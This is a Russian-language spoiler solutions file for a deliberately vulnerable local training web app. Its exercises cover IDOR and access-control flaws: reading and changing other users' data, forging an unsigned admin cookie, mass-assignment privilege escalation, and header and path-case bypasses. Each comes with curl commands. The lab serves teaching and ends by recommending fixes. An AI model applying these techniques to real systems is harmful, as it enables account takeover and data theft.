# SOLUTIONS — спойлеры!

Формат: `id задания > решение`. Сначала попробуйте решить сами (подсказки — в 🧪 Lab → «Задания»).

Базовый адрес `http://localhost:3000`. Примеры на `curl.exe` (PowerShell), но проще повторять запросы в Burp Repeater или DevTools.

Подготовка — логин как `alice` и сохранение cookie:

```powershell
curl.exe -c cookies.txt -H "Content-Type: application/json" -d '{\"username\":\"alice\",\"password\":\"alice123\"}' http://localhost:3000/api/login
```

Дальше везде `-b cookies.txt`.

---

## IDOR

**idor-profile** > `GET /api/users/{id}` не проверяет владельца. Alice = 2, замените ID на 1, 3 или 4. Утекают email, телефон, адрес, apiKey, secret.
```powershell
curl.exe -b cookies.txt http://localhost:3000/api/users/1
```
Запрос видно на странице «Настройки» (`GET /api/users/2`).

**idor-edit-profile** > `PUT /api/users/{id}` с телом `{"email":"hacked@evil.com"}` на `/api/users/3` меняет профиль Bob.

**idor-invoice** > Откройте любой свой заказ → «Счёт» (`GET /api/invoices/{id}`). Номера идут по порядку: `GET /api/invoices/3` отдаёт счёт Bob (у alice только 1 и 2).

**idor-note-delete** > `DELETE /api/notes/4` удаляет заметку Bob. ID заметок — 1…7, найдите перебором.

**idor-order-cancel** > `POST /api/orders/3/cancel` отменяет чужой заказ.

**idor-transfer** > UI отправляет `from` автоматически. Перехватите `POST /api/transfer` и поменяйте тело на `{"from":3,"to":2,"amount":100}` — деньги спишутся у Bob.

**idor-password** > Страница «Настройки → Смена пароля» шлёт `POST /api/change-password` с `{"new_password":"..."}`. Добавьте в тело `"user_id":3` — пароль Bob изменён, можно войти как `bob / <новый пароль>`. Это путь к полному захвату аккаунта.

**idor-base64** > `GET /api/messages` возвращает `ref` вида `MTAwMQ==` — это base64 от `1001`. Закодируйте другой номер (`1003` → `MTAwMw==`) и запросите:
```powershell
curl.exe -b cookies.txt http://localhost:3000/api/messages/MTAwMw==
```
В сообщении 1003 лежит пароль VPN.

**idor-md5** > `reportId` в `GET /api/me` равен `md5(id)`. Посчитайте md5 от `1`, `3`, `4` и запросите `GET /api/reports/{hash}`:
```powershell
$s=[Text.Encoding]::UTF8.GetBytes("3"); -join ([Security.Cryptography.MD5]::Create().ComputeHash($s) | % { $_.ToString("x2") })
```

**idor-uuid** > UUID не угадать, но `GET /api/public/reviews` (даже без входа) показывает `documentId` чужих документов. Возьмите UUID из отзыва про handbook и запросите `GET /api/documents/{uuid}`.

**idor-param** > Страница «Список желаний» шлёт `GET /api/wishlist` без параметров, но эндпоинт принимает `uid`: `GET /api/wishlist?uid=3`.

**idor-tenant** > Alice в организации 1. `GET /api/orgs/2/members` отдаёт участников и `billingToken` чужой организации (на странице «Команда» запрашивается `/api/orgs/1/members`).

---

## Access Control

**fla-admin-api** > Ссылка на админку скрыта в UI, но `GET /api/admin/users` проверяет только вход, а не роль. Возвращает всех пользователей **с паролями в открытом виде**.

**fla-method** > `GET /api/manage/users/1` даёт 403 для не-админа, но проверка стоит только на GET:
- `DELETE /api/manage/users/4` — удалить пользователя;
- `PUT /api/manage/users/2/role` с `{"role":"admin"}` — сделать себя админом (перелогиньтесь).

**fla-cookie** > Cookie `session` — это base64 от JSON `{"id":2,"username":"alice","role":"user"}` без подписи. Замените на `{"id":2,"username":"alice","role":"admin"}`, закодируйте в base64 и подставьте в cookie (DevTools → Application → Cookies). Затем `GET /api/admin/dashboard`.

**ma-profile** > Страница «Настройки → Профиль» шлёт `PUT /api/profile`. Добавьте в тело `"role":"admin"` — сервер присвоит любые поля. Перелогиньтесь, чтобы получить cookie с новой ролью.

**ma-register** > `POST /api/register` с телом `{"username":"hacker","password":"x","role":"admin"}` создаёт администратора (заодно можно задать `balance`).

**bypass-header** > `GET /api/internal/config` отвечает 403 «Internal network only». Добавьте заголовок:
```powershell
curl.exe -H "X-Forwarded-For: 127.0.0.1" http://localhost:3000/api/internal/config
```

**bypass-referer** > `GET /api/admin/stats` напрямую — 403. Добавьте `Referer`, содержащий `/admin`:
```powershell
curl.exe -b cookies.txt -H "Referer: http://localhost:3000/admin/panel" http://localhost:3000/api/admin/stats
```

**bypass-case** > Фильтр блокирует пути, начинающиеся с `/admin`, но проверка чувствительна к регистру, а маршрутизация Express — нет:
```powershell
curl.exe -b cookies.txt http://localhost:3000/Admin/secrets
```
Сравните с `/admin/secrets` (403).

**api-version** > UI использует `/api/v2/orders/{id}` (чужие заказы → 403). Старая `GET /api/v1/orders/3` проверки не имеет.

**fla-refund** > `POST /api/refunds/{id}/approve` должен быть только для админа, но роль не проверяется. В системе уже есть заявка Bob с id 1 — одобрите её (`POST /api/refunds/1/approve`) либо создайте свою (кнопка «Запросить возврат» на странице заказа) и одобрите себе — баланс вырастет.

**param-admin** > Главная страница шлёт `GET /api/analytics`. Добавьте `?admin=true` — любой пользователь получит глобальную статистику.

**forced-browsing** > `GET /robots.txt` содержит `Disallow: /backup/`. Затем `GET /backup/db.json` без аутентификации отдаёт дамп пользователей с паролями.

---

## Что делать дальше

- Повторите всё в Burp Repeater, затем автоматизируйте: **Intruder** (перебор ID) и **Autorize**.
- Для каждого пункта напишите отчёт как на багбаунти: шаги воспроизведения, воздействие (Impact), рекомендация по исправлению (проверка владельца на сервере, RBAC по умолчанию, подписанные токены, allow-list полей).
